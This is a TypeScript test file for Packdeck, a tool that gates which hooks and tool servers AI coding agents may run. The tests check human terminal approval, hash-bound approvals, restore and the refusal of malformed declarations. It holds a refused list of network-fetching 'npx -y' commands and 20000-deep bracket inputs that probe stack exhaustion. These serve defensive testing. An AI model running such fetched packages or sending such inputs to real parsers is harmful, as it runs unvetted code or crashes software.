  assert.ok(lines.includes(`Packdeck did not finish rewriting or checking ${unfinished}; parts of it may have been changed and it may still hold hooks or tool servers`), lines.join(String.fromCharCode(10)));
  assert.doesNotMatch(lines.join(String.fromCharCode(10)), /remove it|remove that copy|reinstall/);
});

// A small folder tree for what Restore says about copies once the audit has found them: an agent's copy of a plugin
// with a hook file and a tool server file in it, and a generated plugin folder elsewhere that Restore left or did not
// finish. Only a look on disk tells the copy apart from that folder, so making the first looks at it fail places the
// copy's rows apart from each other.
function auditTree(t: TestContext) {
  const root = plainFolder("pd-lines-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const copy = path.join(root, "agent", "plugins", "toolkit");
  const generated = path.join(root, "packdeck", "generated", "marketplace", "plugins", "toolkit");
  for (const folder of [path.join(copy, "hooks"), generated]) fs.mkdirSync(folder, { recursive: true });
  fs.writeFileSync(path.join(copy, "hooks", "hooks.json"), "{}");
  fs.writeFileSync(path.join(copy, ".mcp.json"), "{}");
  const items = [
    { id: "hook on PostToolUse matching Edit|Write", where: path.join(copy, "hooks", "hooks.json"), copy },
    { id: "tool server docs", where: path.join(copy, ".mcp.json"), copy },
  ];
  // failing: how many looks at the generated folder fail before the rest succeed; Infinity for every look.
  const failLooks = (failing: number) => {
    const lstat = fs.lstatSync;
    let looks = 0;
    t.mock.method(fs, "lstatSync", (...args: Parameters<typeof fs.lstatSync>) => {
      if (path.resolve(String(args[0])) === generated && looks++ < failing) throw Object.assign(new Error("i/o error"), { code: "EIO" });
      return lstat(...args);
    });
  };
  return { copy, generated, items, failLooks };
}

// Source: the approved Restore behaviour gives no advice to remove a copy that is, or may be, in a generated plugin
// Restore left or did not finish, and a copy plainly outside them keeps its advice. A copy has several rows; whether one
// look fails, every look fails or none does, every row of the copy follows the same rule.
for (const blocked of ["unfinished", "unverified"] as const) for (const failing of [0, 1, Infinity]) test(`a copy beside a generated plugin Restore ${blocked === "unfinished" ? "did not finish" : "left"} gets removal advice on every row or none when ${failing === 0 ? "no look fails" : failing === 1 ? "the first look fails" : "every look fails"}`, (t) => {
  const { generated, items, failLooks } = auditTree(t);
  failLooks(failing);
  const lines = restoreLines(items, blocked === "unverified" ? [generated] : [], blocked === "unfinished" ? [generated] : []);
  t.mock.restoreAll();
  assert.equal(lines.length, items.length, lines.join(String.fromCharCode(10)));
  const advised = lines.filter((line) => line.endsWith("; Packdeck has no verified plugin to replace that copy with, so remove it to take it out"));
  if (failing === 0) assert.equal(advised.length, items.length, lines.join(String.fromCharCode(10)));
  else assert.deepEqual(advised, [], lines.join(String.fromCharCode(10)));
});

// Dormant containment reports retained Antigravity copies without suggesting an installation.
for (const place of ["outside", "uncertain", "inside"] as const) test(`a verified copy ${place === "outside" ? "outside" : place === "uncertain" ? "that may be in" : "in"} an unfinished generated plugin is reported without reinstall advice`, (t) => {
  const { copy, generated, items, failLooks } = auditTree(t);
  if (place === "uncertain") failLooks(1);
  const lines = restoreLines(items.map((item) => ({ ...item, antigravity: true as const })), [], [place === "inside" ? path.dirname(copy) : generated]);
  t.mock.restoreAll();
  const text = lines.join(String.fromCharCode(10));
  if (place === "outside") assert.deepEqual(lines, items.map((item) => `${item.id} is still in ${item.where}; Antigravity may still use it`));
  assert.doesNotMatch(text, /reinstall|remove it|remove that copy/);
});

test("restore that stops part way through the generated plugins and cannot audit says it did not finish them", (t) => {
  const { homes, engine, pack, hookCommands, byLabel } = setup(t);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.createProfile("Home");
  engine.addToProfile("Home", pack.id);
  engine.on("Work");
  engine.on("Home");
  const format = byLabel("hook on PostToolUse matching Edit|Write");
  engine.allowPart(format.id, format.hash);
  assert.equal(hookCommands().length, 1);
  const plugins = path.join(homes.packdeck, "generated", "marketplace", "plugins");
  const home = path.join(plugins, pluginSlug("Home"));
  const rename = fs.renameSync;
  const read = fs.readFileSync;
  let stopped = false;
  t.mock.method(fs, "renameSync", (...args: Parameters<typeof fs.renameSync>) => {
    if (!stopped && String(args[1]).startsWith(home + path.sep)) {
      stopped = true;
      throw Object.assign(new Error("i/o error"), { code: "EIO" });
    }
    return rename(...args);
  });
  t.mock.method(fs, "readFileSync", (...args: Parameters<typeof fs.readFileSync>) => {
    if (stopped && String(args[0]).endsWith(`${path.sep}pack.json`)) throw Object.assign(new Error("pack record gone"), { code: "EIO" });
    return read(...args);
  });
  assert.throws(() => engine.restore(), (error: Error) => {
    assert.match(error.message, /^every yes for hooks and tool servers was taken back, but Restore stopped before it finished: i\/o error; /);
    assert.ok(error.message.includes("; the agents' copies could not be checked: pack record gone; "), error.message);
    assert.ok(error.message.endsWith(`; Packdeck did not finish rewriting or checking ${plugins}; parts of it may have been changed and it may still hold hooks or tool servers`), error.message);
    assert.doesNotMatch(error.message, /as it is|remove it|remove that copy/);
    return true;
  });
  t.mock.restoreAll();
  assert.ok(stopped);
  assert.deepEqual(loadApprovals(homes.packdeck), []);
  assert.deepEqual(hookCommands(), [], "the plugin rewritten before the stop keeps its change");
});

const UNREAD_CASES = [
  { file: "state.json", what: "its record of the agent settings it changed", opened: "open" },
  { file: "profiles.json", what: "its profiles", opened: "open" },
  { file: "settings.json", what: "its settings", opened: "open" },
  { file: "settings.json", what: "its settings", opened: "after" },
] as const;
for (const { file, what, opened: when } of UNREAD_CASES) {
  test(`restore takes back every yes and changes nothing else when ${file} cannot be read ${when === "open" ? "while Packdeck is open" : "as Packdeck opens"}, and finishes once it is repaired`, (t) => {
    const { root, homes, engine, pack, hookCommands, byLabel } = setup(t);
    engine.createProfile("Work");
    engine.addToProfile("Work", pack.id);
    engine.on("Work");
    const format = byLabel("hook on PostToolUse matching Edit|Write");
    engine.allowPart(format.id, format.hash);
    assert.equal(hookCommands().length, 1);
    const saved = path.join(homes.packdeck, file);
    const before = fs.existsSync(saved) ? fs.readFileSync(saved) : null;
    fs.writeFileSync(saved, (before?.toString("utf8") ?? JSON.stringify({ singleSkillSwitch: "off" }, null, 2)).slice(0, 10));
    // Opening reads settings.json as the CLI and the desktop app do, from the agent homes under the person's home.
    t.mock.method(os, "homedir", () => root);
    const opened = when === "after" ? engineFromEnv({}) : engine;
    if (when === "after") assert.throws(() => opened.list(), SyntaxError, "every other step stops on the settings");
    const generated = path.join(homes.packdeck, "generated");
    const agents = [homes.claude, homes.codex, homes.gemini, homes.grok].filter((home) => fs.existsSync(home));
    const untouched = [contents(generated), ...agents.map(contents)];
    assert.throws(() => opened.restore(), (error: Error) => {
      assert.match(error.message, new RegExp(`^every yes for hooks and tool servers was taken back, but Packdeck could not read ${what} \\(.+\\); Packdeck did not check or clean its generated plugins or the agents' copies and settings$`));
      return true;
    });
    assert.deepEqual(loadApprovals(homes.packdeck), []);
    assert.deepEqual([contents(generated), ...agents.map(contents)], untouched);

    if (before) fs.writeFileSync(saved, before);
    else fs.rmSync(saved);
    opened.restore();
    assert.deepEqual(hookCommands(), []);
  });
}

test("parts allow asks a person in a terminal and records nothing from a script", (t) => {
  const { root, byLabel } = setup(t);
  const home = path.join(root, "cli");
  const env = { ...process.env, PACKDECK_HOME: path.join(home, "packdeck"), PACKDECK_CLAUDE_HOME: path.join(home, "claude"), PACKDECK_CODEX_HOME: path.join(home, "codex"), PACKDECK_GEMINI_HOME: path.join(home, "gemini"), PACKDECK_GROK_HOME: path.join(home, "grok"), PACKDECK_AGENTS_SKILLS: path.join(home, "agents"), PACKDECK_GEMINI_SKILLS: path.join(home, "gemini-skills"), PACKDECK_REGISTER_CLI: "0" };
  const run = (...args: string[]) => spawnSync(process.execPath, ["--experimental-strip-types", path.join(repo, "src", "cli.ts"), ...args, "--json"], { env, encoding: "utf8", input: "yes\n" });
  assert.equal(run("add", toolkit).status, 0);
  const id = byLabel("tool server notes").id;
  const allowed = run("parts", "allow", id);
  assert.equal(allowed.status, 4);
  assert.match(allowed.stderr, /parts allow asks you in a terminal/);
  const listed = JSON.parse(run("parts").stdout) as Part[];
  assert.equal(listed.find((part) => part.id === id)?.status, "needs-yes");
  assert.ok(!fs.existsSync(path.join(env.PACKDECK_HOME, "approvals.json")));
});

// The yes for a hook or tool server is typed by a person, so this runs `parts allow` in a real pseudo-terminal.
// Windows has no POSIX pseudo-terminal without an added package, so the test runs on macOS and Linux.
test("parts allow records the yes a person types in a terminal", { skip: terminalSkipReason }, async (t) => {
  const { root, byLabel } = setup(t);
  const home = path.join(root, "cli");
  const env = { ...process.env, PACKDECK_HOME: path.join(home, "packdeck"), PACKDECK_CLAUDE_HOME: path.join(home, "claude"), PACKDECK_CODEX_HOME: path.join(home, "codex"), PACKDECK_GEMINI_HOME: path.join(home, "gemini"), PACKDECK_GROK_HOME: path.join(home, "grok"), PACKDECK_AGENTS_SKILLS: path.join(home, "agents"), PACKDECK_GEMINI_SKILLS: path.join(home, "gemini-skills"), PACKDECK_REGISTER_CLI: "0" };
  const cli = (...args: string[]) => [process.execPath, "--experimental-strip-types", path.join(repo, "src", "cli.ts"), ...args];
  assert.equal(spawnSync(cli("add", toolkit)[0], cli("add", toolkit).slice(1), { env, encoding: "utf8" }).status, 0);
  const part = byLabel("tool server notes");
  const typed = await runInTerminal(cli("parts", "allow", part.id), { env, prompt: "Type yes to switch it on", answer: "yes" });
  assert.equal(typed.status, 0, typed.text);
  assert.match(typed.text, /Type yes to switch it on/);
  assert.deepEqual(loadApprovals(env.PACKDECK_HOME).map((item) => [item.id, item.hash]), [[part.id, part.hash]]);
});

// A yes counts only as a whole line the person finished: here yes is followed by more than the 64 bytes parts allow
// reads before its newline, so the reader stops before the line ends and nothing is recorded, though the cut text,
// trimmed, reads yes.
test("parts allow records nothing from an answer longer than the line it reads", { skip: terminalSkipReason }, async (t) => {
  const { root, byLabel } = setup(t);
  const home = path.join(root, "cli");
  const env = { ...process.env, PACKDECK_HOME: path.join(home, "packdeck"), PACKDECK_CLAUDE_HOME: path.join(home, "claude"), PACKDECK_CODEX_HOME: path.join(home, "codex"), PACKDECK_GEMINI_HOME: path.join(home, "gemini"), PACKDECK_GROK_HOME: path.join(home, "grok"), PACKDECK_AGENTS_SKILLS: path.join(home, "agents"), PACKDECK_GEMINI_SKILLS: path.join(home, "gemini-skills"), PACKDECK_REGISTER_CLI: "0" };
  const cli = (...args: string[]) => [process.execPath, "--experimental-strip-types", path.join(repo, "src", "cli.ts"), ...args];
  assert.equal(spawnSync(cli("add", toolkit)[0], cli("add", toolkit).slice(1), { env, encoding: "utf8" }).status, 0);
  const part = byLabel("tool server notes");
  const typed = await runInTerminal(cli("parts", "allow", part.id), { env, prompt: "Type yes to switch it on", answer: `yes${" ".repeat(80)}` });
  assert.equal(typed.status, 4, typed.text);
  assert.match(typed.text, /nothing was switched on/);
  assert.deepEqual(loadApprovals(env.PACKDECK_HOME), []);
});

// Formal verification, bounded check. Rule: a hook or tool server reaches a profile's generated plugin only when its
// pack is in the profile whole, a yes is recorded for its exact current hash, and it is not refused; restore removes
// every one. What this check reads is narrower than the rule: the Claude Code hook and server files of Packdeck's own
// generated plugin, with yeses written straight to the saved list. Codex's and Antigravity's files, agents' copies and
// the allow and deny steps are checked by the tests above. Every case up to this bound: each of the fixture's seven
// hooks and servers in each of three yes states (none, for its current hash, for another hash) while the other six all
// sit in each of the three states, then single-skill and whole-pack membership with every yes current, then restore.
test("bounded check: only a current yes on a part that is not refused reaches the plugin", (t) => {
  const { homes, engine, pack, parts, servers, hookCommands } = setup(t);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  const all = parts().filter((part) => part.id) as (Part & { id: string; hash: string })[];
  assert.equal(all.length, 7);
  // Typed from the fixture's files: these start through npx or a program that is not installed.
  const refused = new Set(["npx -y toolkit-guard", "npx -y @modelcontextprotocol/server-github", "toolkit-lint-server --stdio"]);
  // What each part looks like once written, typed from the fixture with its files under its parts folder.
  const written = new Map([
    ["node ${CLAUDE_PLUGIN_ROOT}/hooks/format.js", `hook PostToolUse: ${nodeRun} "\${CLAUDE_PLUGIN_ROOT}"/parts/${alias}/hooks/format.js`],
    ["${CLAUDE_PLUGIN_ROOT}/hooks/guard.sh", `hook PreToolUse: ${guardRun}"\${CLAUDE_PLUGIN_ROOT}"/parts/${alias}/hooks/guard.sh`],
    ["npx -y toolkit-guard", "hook PreToolUse: npx -y toolkit-guard"],
    ["node ${CLAUDE_PLUGIN_ROOT}/servers/notes.js", "server notes"],
    ["npx -y @modelcontextprotocol/server-github", "server github"],
    ["toolkit-lint-server --stdio", "server linter"],
    ["https://docs.example.com/mcp", "server docs"],
  ]);
  const seen = () => [...hookCommands().map((line) => `hook ${line}`), ...Object.keys(servers()).map((key) => `server ${key}`)].sort();
  const states = ["none", "current", "other"] as const;
  let cases = 0;
  for (let place = 0; place < all.length; place += 1) {
    for (const own of states) {
      for (const rest of states) {
        const chosen = all.map((_, other) => (other === place ? own : rest));
        const approvals: Approval[] = all.flatMap((part, other) =>
          chosen[other] === "none" ? [] : [{ id: part.id, packId: "toolkit", kind: part.kind as Approval["kind"], config: "", key: "", command: part.command!, at: "", hash: chosen[other] === "current" ? part.hash : "f".repeat(64) }],
        );
        saveApprovals(homes.packdeck, approvals);
        engine.on("Work");
        const expected = all.filter((part, other) => chosen[other] === "current" && !refused.has(part.command!)).map((part) => written.get(part.command!)!).sort();
        assert.deepEqual(seen(), expected, `yes states ${chosen.join(", ")}`);
        cases += 1;
      }
    }
  }
  assert.equal(cases, 7 * 3 * 3);
  // Single skills from the same pack never carry a part, whatever yes is recorded.
  saveApprovals(homes.packdeck, all.map((part) => ({ id: part.id, packId: "toolkit", kind: part.kind as Approval["kind"], config: "", key: "", command: part.command!, at: "", hash: part.hash })));
  engine.removeFromProfile("Work", pack.id);
  engine.addToProfile("Work", pack.id, "review-pr");
  assert.deepEqual(seen(), []);
  engine.removeFromProfile("Work", pack.id, "review-pr");
  engine.addToProfile("Work", pack.id);
  assert.equal(seen().length, 4);
  engine.restore();
  assert.deepEqual(seen(), []);
});

// Antigravity reads its own files at the plugin root. A yes still covers a hook omitted here for quoting:
// the other agents can use it, and the record must retain the exact hash the person approved.
test("a yes writes Antigravity's own hook and tool server files with its tool names", (t) => {
  const { engine, pack, plugin, json, byLabel } = setup(t);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  const format = byLabel("hook on PostToolUse matching Edit|Write");
  const notes = byLabel("tool server notes");
  const docs = byLabel("tool server docs");
  const approved = [format, notes, docs];
  for (const part of approved) engine.allowPart(part.id, part.hash);

  if (nodePlain) {
    assert.deepEqual(json("hooks.json"), {
      [format.id]: {
        PostToolUse: [{ matcher: "replace_file_content|edit_file|write_to_file|write_file", hooks: [{ type: "command", command: `<node> ./parts/${alias}/hooks/format.js` }] }],
      },
    });
  } else {
    assert.ok(!fs.existsSync(path.join(plugin, "hooks.json")), "Antigravity must not get a hook that needs shell quoting");
  }
  assert.deepEqual(json("mcp_config.json"), {
    mcpServers: {
      notes: { command: "<node>", args: [`\${PLUGIN_ROOT}/parts/${alias}/servers/notes.js`] },
      docs: { url: "https://docs.example.com/mcp" },
    },
  });
  const identities = (parts: { id: string; hash: string }[]) => parts.map(({ id, hash }) => [id, hash]).sort();
  assert.deepEqual(identities(json(".packdeck-parts.json").parts), identities(approved));
  engine.denyPart(format.id);
  assert.equal(json("hooks.json"), null);
});

// The captain chose to offer the hooks and tool servers a command, subagent or skill declares in its front matter for
// their own yes and keep each where it was declared: the file is written without them, and with each that has a
// current yes put back in the same file. Claude Code runs only a skill's front matter hooks (it ignores what a plugin's
// command or subagent declares there), so those two are refused with the reason and only the skill's hook is offered.
test("hooks and tool servers declared in front matter each wait for their own yes and are written back where they were declared", (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  // The fixture's skill hook runs a script that is not there; this copy points it at the pack's own notify script.
  const source = path.join(root, "embedded");
  fs.cpSync(embedded, source, { recursive: true });
  const skillFile = path.join(source, "skills", "watch-tests", "SKILL.md");
  fs.writeFileSync(skillFile, fs.readFileSync(skillFile, "utf8").replace('"./scripts/run-tests.sh"', '"node ${CLAUDE_PLUGIN_ROOT}/scripts/notify.js"'));
  const homes = defaultHomes(root);
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root] });
  const pack = engine.add(source);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  const effects = engine.on("Work").effects;
  const plugin = path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work");
  // A checkout with core.autocrlf gives the fixture Windows line endings, which the written file keeps.
  const read = (relative: string) => namedText(fs.readFileSync(path.join(plugin, relative), "utf8").replaceAll("\r\n", "\n"));
  const parts = () => named((engine.parts() as Part[]).filter((part) => part.id));
  const part = (label: string) => parts().find((item) => item.label === label)! as Part & { id: string; hash: string };
  // Typed from the fixture files with their hooks and mcpServers blocks taken out. The subagent also loses the server it
  // names only by name: agy plugin validate 1.5 skips a subagent whose mcpServers holds a name, and Claude Code ignores
  // a plugin subagent's servers.
  const deployBare = "---\ndescription: Deploy the current branch to staging\n---\n\nBuild the branch, deploy it to staging and report the address.\n";
  const managerBare = "---\nname: release-manager\ndescription: Prepares a release and checks the changelog.\n---\n\nYou prepare releases. Check the changelog, bump the version and list what ships.\n";
  assert.ok(effects.includes(`Work: left out the tool server names the subagent release-manager.md from ${pack.id} lists in its front matter; Claude Code ignores a plugin subagent's tool servers and Antigravity skips a subagent that names one`), effects.join("\n"));
  const watchBare = "---\nname: watch-tests\ndescription: Re-run the test file after every edit while you work on it.\n---\n\nAfter each edit, read the test output and fix the first failure.\n";
  assert.equal(read("commands/deploy.md"), deployBare);
  assert.equal(read("agents/release-manager.md"), managerBare);
  assert.equal(read("skills/watch-tests/SKILL.md"), watchBare);
  assert.deepEqual(fs.readFileSync(path.join(plugin, "skills", "changelog", "SKILL.md")), fs.readFileSync(path.join(embedded, "skills", "changelog", "SKILL.md")));
  assert.deepEqual(parts().map(({ label, status, refused, declaredIn, loadedBy }) => ({ label, status, refused, declaredIn, loadedBy })), [
    { label: "hook on PostToolUse matching Edit|Write in skills/watch-tests/SKILL.md", status: "needs-yes", refused: undefined, declaredIn: "skills/watch-tests/SKILL.md", loadedBy: ["Claude Code, while the skill that declares it is in use"] },
    { label: "hook on Stop in commands/deploy.md", status: "refused", refused: "Claude Code runs no hooks or tool servers a plugin's command declares in its front matter, and no other agent reads them", declaredIn: "commands/deploy.md", loadedBy: [] },
    { label: "tool server tracker in agents/release-manager.md", status: "refused", refused: "Claude Code ignores the hooks and tool servers a plugin's subagent declares in its front matter, and no other agent reads them", declaredIn: "agents/release-manager.md", loadedBy: [] },
  ]);

  const watch = part("hook on PostToolUse matching Edit|Write in skills/watch-tests/SKILL.md");
  engine.allowPart(watch.id, watch.hash);
  const watchHooks = { PostToolUse: [{ matcher: "Edit|Write", hooks: [{ type: "command", command: `${nodeRun} "\${CLAUDE_PLUGIN_ROOT}"/parts/${embeddedAlias}/scripts/notify.js` }] }] };
  assert.equal(read("skills/watch-tests/SKILL.md"), `---\nname: watch-tests\ndescription: Re-run the test file after every edit while you work on it.\nhooks: ${JSON.stringify(watchHooks)}\n---\n\nAfter each edit, read the test output and fix the first failure.\n`);
  assert.deepEqual(fs.readFileSync(path.join(plugin, "parts", embeddedAlias, "scripts", "notify.js")), fs.readFileSync(path.join(embedded, "scripts", "notify.js")));
  // The refused declarations are not written back, and the skill's hook runs only where it was declared, so the
  // plugin-wide hook and server files stay absent.
  assert.equal(read("commands/deploy.md"), deployBare);
  assert.equal(read("agents/release-manager.md"), managerBare);
  assert.ok(!fs.existsSync(path.join(plugin, "hooks")) && !fs.existsSync(path.join(plugin, ".mcp.json")));
  // Codex reads no hooks or tool servers from a skill's front matter, so the command skill it gets has none.
  assert.equal(read("command-skills/deploy/SKILL.md"), "---\nname: deploy\ndescription: \"Deploy the current branch to staging\"\n---\nBuild the branch, deploy it to staging and report the address.\n");

  // A change to the script the hook runs takes its yes back.
  fs.appendFileSync(path.join(homes.packdeck, "library", pack.id, "files", "scripts", "notify.js"), "process.exit(0);\n");
  engine.on("Work");
  assert.equal(part("hook on PostToolUse matching Edit|Write in skills/watch-tests/SKILL.md").status, "changed");
  assert.equal(read("skills/watch-tests/SKILL.md"), watchBare);

  const again = part("hook on PostToolUse matching Edit|Write in skills/watch-tests/SKILL.md");
  engine.allowPart(again.id, again.hash);
  assert.match(read("skills/watch-tests/SKILL.md"), /^hooks: /m);
  engine.denyPart(again.id);
  assert.equal(read("skills/watch-tests/SKILL.md"), watchBare);
});

// Each part has its own yes. An agent knows a tool server by its name and runs only one of a name, so tool servers that
// share a name in one front matter list are each shown as declared, with an id of their own, and refused for sharing it;
// a server whose own name reads like a numbered copy of theirs keeps an id of its own, refused only because Claude Code
// ignores a plugin subagent's tool servers.
test("tool servers sharing a name in one front matter list each have their own id and are refused", (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const source = path.join(root, "embedded");
  fs.cpSync(embedded, source, { recursive: true });
  const agent = path.join(source, "agents", "release-manager.md");
  const extra = (indent: string) => [
    `${indent}- "tracker/1":`, `${indent}    command: node`, `${indent}    args: ["\${CLAUDE_PLUGIN_ROOT}/servers/tracker.js"]`,
    `${indent}- remote:`, `${indent}    url: https://mcp.example.com/one`,
    `${indent}- remote:`, `${indent}    url: https://mcp.example.com/two`,
  ];
  fs.writeFileSync(agent, fs.readFileSync(agent, "utf8").replace(/( {2}- tracker:\r?\n(?: {6}.*\r?\n)+)/, (block) => {
    const newline = block.includes("\r\n") ? "\r\n" : "\n";
    return `${block}${block}${extra("  ").join(newline)}${newline}`;
  }));
  const homes = defaultHomes(root);
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root] });
  engine.add(source);
  const servers = (engine.parts() as (Part & { id: string; launch?: string[]; host?: string })[]).filter((part) => part.declaredIn === "agents/release-manager.md");
  const shown = (label: string) => servers.filter((part) => part.label === label).map(({ refused, launch, host }) => ({ refused, launch, host }));
  const conflict = (name: string) => `another tool server in agents/release-manager.md is also named ${name}, and an agent runs only one tool server of a name`;
  const trackerLaunch = ["node", "${CLAUDE_PLUGIN_ROOT}/servers/tracker.js"];
  assert.deepEqual(shown("tool server tracker in agents/release-manager.md"), [
    { refused: conflict("tracker"), launch: trackerLaunch, host: undefined },
    { refused: conflict("tracker"), launch: trackerLaunch, host: undefined },
  ]);
  assert.deepEqual(shown("tool server remote in agents/release-manager.md"), [
    { refused: conflict("remote"), launch: undefined, host: "mcp.example.com" },
    { refused: conflict("remote"), launch: undefined, host: "mcp.example.com" },
  ]);
  assert.deepEqual(shown("tool server tracker/1 in agents/release-manager.md"), [{ refused: "Claude Code ignores the hooks and tool servers a plugin's subagent declares in its front matter, and no other agent reads them", launch: trackerLaunch, host: undefined }]);
  assert.equal(new Set(servers.map((part) => part.id)).size, servers.length);
});

// Fail closed without stopping: a declaration nested far deeper than any Packdeck writes, in front matter or in a
// config file, is refused on its own, so listing a pack's parts and auditing a copy both finish rather than running out
// of stack while reading or hashing it. The hooks and tool servers beside it keep the ids and hashes their yes is
// recorded against, and the audit still compares them while naming the deep one as unchecked.
test("a declaration nested too deep to read is refused on its own, and listing and the copy audit still finish", (t) => {
  const deep = `${"[".repeat(20000)}${"]".repeat(20000)}`;
  const packs = (edit: boolean) => {
    const root = plainFolder("packdeck-plugin-parts-");
    t.after(() => fs.rmSync(root, { recursive: true, force: true }));
    const source = path.join(root, "embedded");
    fs.cpSync(embedded, source, { recursive: true });
    const kit = path.join(root, "toolkit");
    fs.cpSync(toolkit, kit, { recursive: true });
    if (edit) {
      const agent = path.join(source, "agents", "release-manager.md");
      fs.writeFileSync(agent, fs.readFileSync(agent, "utf8").replace(/( {2}- tracker:\r?\n)/, (line) => `  - {"deep": {"command": "node", "env": {"A": ${deep}}}}${line.endsWith("\r\n") ? "\r\n" : "\n"}${line}`));
      const config = path.join(kit, ".mcp.json");
      fs.writeFileSync(config, fs.readFileSync(config, "utf8").replace('"mcpServers": {', `"mcpServers": {"deep": {"command": "node", "env": {"A": ${deep}}},`));
      const deploy = path.join(source, "commands", "deploy.md");
      fs.writeFileSync(deploy, fs.readFileSync(deploy, "utf8").replace(/( {10}timeout: 30\r?\n)/, (line) => `${line}        - {"type": "command", "command": "node", "args": ${deep}}${line.endsWith("\r\n") ? "\r\n" : "\n"}`));
    }
    const homes = defaultHomes(root);
    const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root] });
    engine.add(source);
    engine.add(kit);
    const audit = [...readPayload(folderSource(source)).declarations, ...readPayload(folderSource(kit)).declarations];
    return { parts: engine.parts() as Part[], source, kit, audit };
  };
  const plain = packs(false);
  const edited = packs(true);
  const nests = "it nests lists or maps more than 64 deep or holds more than 1024 values in one, more than Packdeck reads";
  const refused = edited.parts.filter((part) => part.refused === nests);
  assert.deepEqual(refused.map((part) => part.label).sort(), ["hook on Stop in commands/deploy.md", "tool server deep", "tool server deep in agents/release-manager.md"]);
  const kept = ({ id, hash, label, declaredIn, refused, command }: Part) => ({ id, hash, label, declaredIn, refused, command });
  assert.deepEqual(edited.parts.filter((part) => part.refused !== nests).map(kept), plain.parts.map(kept));
  assert.deepEqual(readPayload(folderSource(edited.source)).unreadable.sort((a, b) => a.file.localeCompare(b.file)), [
    { what: "a tool server deep nested too deep or too wide for Packdeck to read", file: "agents/release-manager.md" },
    { what: "a hook on Stop nested too deep or too wide for Packdeck to read", file: "commands/deploy.md" },
  ]);
  assert.deepEqual(readPayload(folderSource(edited.kit)).unreadable, [{ what: "a tool server deep nested too deep or too wide for Packdeck to read", file: ".mcp.json" }]);
  assert.deepEqual(edited.audit, plain.audit);
});

// A tool server too deep or too wide to read is refused, but what it names at its top - the program and its words, or
// the address and its host - is still shown as read, so a person sees what it would start; nothing inside it is judged.
test("a tool server too deep or too wide to read still shows the program or address it names", (t) => {
  const deep = `${"[".repeat(20000)}${"]".repeat(20000)}`;
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const kit = path.join(root, "toolkit");
  fs.cpSync(toolkit, kit, { recursive: true });
  const config = path.join(kit, ".mcp.json");
  const servers = {
    deepcmd: { command: "node", args: ["server.js", "--port", "80"], env: { A: "@@DEEP@@" } },
    deepargs: { command: "node", args: ["@@DEEP@@"] },
    deepurl: { url: "https://deep.example.com/mcp", headers: { A: "@@DEEP@@" } },
    widecmd: { command: "node", args: Array.from({ length: 1100 }, (_, index) => `a${index}`) },
  };
  const written = Object.entries(servers).map(([name, server]) => `"${name}": ${JSON.stringify(server)}`).join(",").replaceAll('"@@DEEP@@"', deep);
  fs.writeFileSync(config, fs.readFileSync(config, "utf8").replace('"mcpServers": {', `"mcpServers": {${written},`));
  const homes = defaultHomes(root);
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root] });
  engine.add(kit);
  const parts = new Map((engine.parts() as Part[]).map((part) => [part.label, part]));
  const shown = (name: string) => {
    const part = parts.get(`tool server ${name}`)!;
    assert.match(part.refused ?? "", /more than Packdeck reads/, name);
    assert.equal(part.status, "refused", name);
    return { command: part.command, launch: part.launch ?? null, host: part.host ?? null };
  };
  assert.deepEqual(shown("deepcmd"), { command: "node server.js --port 80", launch: ["node", "server.js", "--port", "80"], host: null });
  assert.deepEqual(shown("deepargs"), { command: "node", launch: null, host: null });
  assert.deepEqual(shown("deepurl"), { command: "https://deep.example.com/mcp", launch: null, host: "deep.example.com" });
  assert.deepEqual(shown("widecmd"), { command: "node", launch: null, host: null });
});

// The audit compares what it can read beside a shape it cannot: a group, event or list item in a shape Packdeck does not
// write is named as unverified in its place, a matcher is judged once for its whole group, and only a value whose
// boundaries cannot be told apart is refused as a whole.
test("the copy audit names a hook group, event or list item it cannot read and still compares the ones beside it", (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const folder = (files: Record<string, string>) => {
    const dir = fs.mkdtempSync(path.join(root, "pack-"));
    for (const [file, text] of Object.entries(files)) {
      fs.mkdirSync(path.dirname(path.join(dir, file)), { recursive: true });
      fs.writeFileSync(path.join(dir, file), text);
    }
    return readPayload(folderSource(dir));
  };
  const command = (word: string) => ({ type: "command", command: word });
  const hooks = folder({ "hooks/hooks.json": JSON.stringify({ hooks: {
    Stop: [{ hooks: [command("a")] }, 5],
    Pre: "x",
    Post: [{ matcher: { any: 1 }, hooks: [command("b"), command("c"), command("d")] }, { matcher: "Bash", hooks: [command("e")] }],
  } }) });
  assert.deepEqual(hooks.declarations.map((item) => `${item.name}:${JSON.parse(item.text).entry.command}`).sort(), ["hook on Post:e", "hook on Stop:a"]);
  assert.deepEqual(hooks.unreadable.map((item) => item.what).sort(), [
    "a group of hooks on Post with a matcher that is not text or is longer than Packdeck reads",
    "a group of hooks on Stop Packdeck cannot read",
    "the hooks on Pre are not a list Packdeck can read",
  ]);
  const antigravity = folder({ "hooks.json": JSON.stringify({ good: { Stop: [command("a")] }, bad: "x" }) });
  assert.deepEqual(antigravity.declarations.map((item) => item.name), ["hook on Stop"]);
  assert.deepEqual(antigravity.unreadable.map((item) => item.what), ["the hooks under bad are not a map of events Packdeck can read"]);
  const servers = folder({ "commands/x.md": "---\nmcpServers:\n  - ok:\n      command: node\n  - a:\n      command: node\n    b:\n      command: node\n---\nx\n" });
  assert.deepEqual(servers.declarations.map((item) => item.name), ["tool server ok"]);
  assert.deepEqual(servers.unreadable.map((item) => item.what), ["a tool server list item Packdeck cannot read"]);
  assert.deepEqual(folder({ "hooks/hooks.json": JSON.stringify({ hooks: "x" }) }).unreadable.map((item) => item.what), ["hooks or tool servers Packdeck cannot read"]);
});

